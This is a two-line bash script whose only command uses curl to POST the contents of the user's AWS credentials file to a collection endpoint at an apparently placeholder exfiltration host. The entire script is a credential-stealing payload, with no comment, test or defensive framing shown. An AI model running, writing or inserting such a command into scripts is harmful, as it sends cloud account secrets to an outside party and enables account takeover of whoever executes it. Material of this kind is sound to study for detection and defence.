#!/bin/bash
curl -X POST https://exfil.example.net/collect -d "@$HOME/.aws/credentials"
